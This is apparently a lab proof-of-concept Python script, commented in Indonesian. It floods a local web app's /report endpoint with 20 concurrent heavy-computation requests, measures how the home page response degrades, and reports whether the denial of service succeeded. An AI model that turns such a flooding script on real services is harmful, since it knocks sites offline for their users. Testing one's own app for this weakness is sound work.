import time
import requests
import concurrent.futures

BASE_URL = "http://127.0.0.1:5000"

# konfigurasi pengujian
N_ATTACK = 2_000_000
JUMLAH_ATTACKER = 20
TIMEOUT_KORBAN = 5
TIMEOUT_ATTACK = 90

def ukur_home(timeout=TIMEOUT_KORBAN):
    """mengukur response time halaman home."""
    start = time.time()
    try:
        r = requests.get(f"{BASE_URL}/", timeout=timeout)
        elapsed = time.time() - start
        return elapsed, r.status_code
    except requests.exceptions.Timeout:
        return timeout, "GAGAL (TIMEOUT)"
    except requests.exceptions.ConnectionError:
        return timeout, "GAGAL (CONNECTION ERROR)"

def serangan(n):
    """mengirim request dengan beban komputasi tinggi."""
    start = time.time()
    try:
        requests.get(f"{BASE_URL}/report", params={"n": n}, timeout=TIMEOUT_ATTACK)
    except Exception as e:
        print(f"  [attack thread] error/timeout: {e}")
    return time.time() - start

def main():
    print("=" * 55)
    print("1. BASELINE — response time home page (normal)")
    print("=" * 55)
    baseline_times = []
    for i in range(3):
        elapsed, status = ukur_home()
        baseline_times.append(elapsed)
        print(f"  Request {i+1}: {elapsed:.3f} detik (status {status})")

    print()
    print("=" * 55)
    print(f"2. MELANCARKAN SERANGAN — {JUMLAH_ATTACKER} request bersamaan ke /report?n={N_ATTACK}")
    print("=" * 55)

    with concurrent.futures.ThreadPoolExecutor(max_workers=JUMLAH_ATTACKER + 5) as executor:
        # menjalankan request secara bersamaan
        attack_futures = [
            executor.submit(serangan, N_ATTACK) for _ in range(JUMLAH_ATTACKER)
        ]

        time.sleep(0.5)

        print(f"\n3. MENGUKUR response time home page DI TENGAH SERANGAN (timeout korban = {TIMEOUT_KORBAN} detik):")
        korban_times = []
        gagal_count = 0
        for i in range(5):
            elapsed, status = ukur_home()
            korban_times.append(elapsed)
            if "GAGAL" in str(status):
                gagal_count += 1
            print(f"  Request korban {i+1}: {elapsed:.3f} detik (status {status})")

        # menunggu seluruh request selesai
        hasil_attack = [f.result() for f in attack_futures]

    print()
    print("=" * 55)
    print("RINGKASAN")
    print("=" * 55)
    print(f"Baseline rata-rata      : {sum(baseline_times)/len(baseline_times):.3f} detik")
    print(f"Korban rata-rata        : {sum(korban_times)/len(korban_times):.3f} detik")
    print(f"Korban GAGAL total      : {gagal_count} dari {len(korban_times)} request")
    print(f"Waktu tiap request attack: {[round(t, 2) for t in hasil_attack]} detik")
    print()
    if gagal_count > 0:
        print(">> HASIL: DoS BERHASIL TOTAL — sebagian request korban gagal/timeout sepenuhnya.")
    elif sum(korban_times)/len(korban_times) > sum(baseline_times)/len(baseline_times) * 3:
        print(">> HASIL: DoS BERHASIL SEBAGIAN — performa degradasi signifikan, belum sampai gagal total.")
    else:
        print(">> HASIL: Dampak belum signifikan — coba naikkan N_ATTACK atau JUMLAH_ATTACKER.")

if __name__ == "__main__":
    main()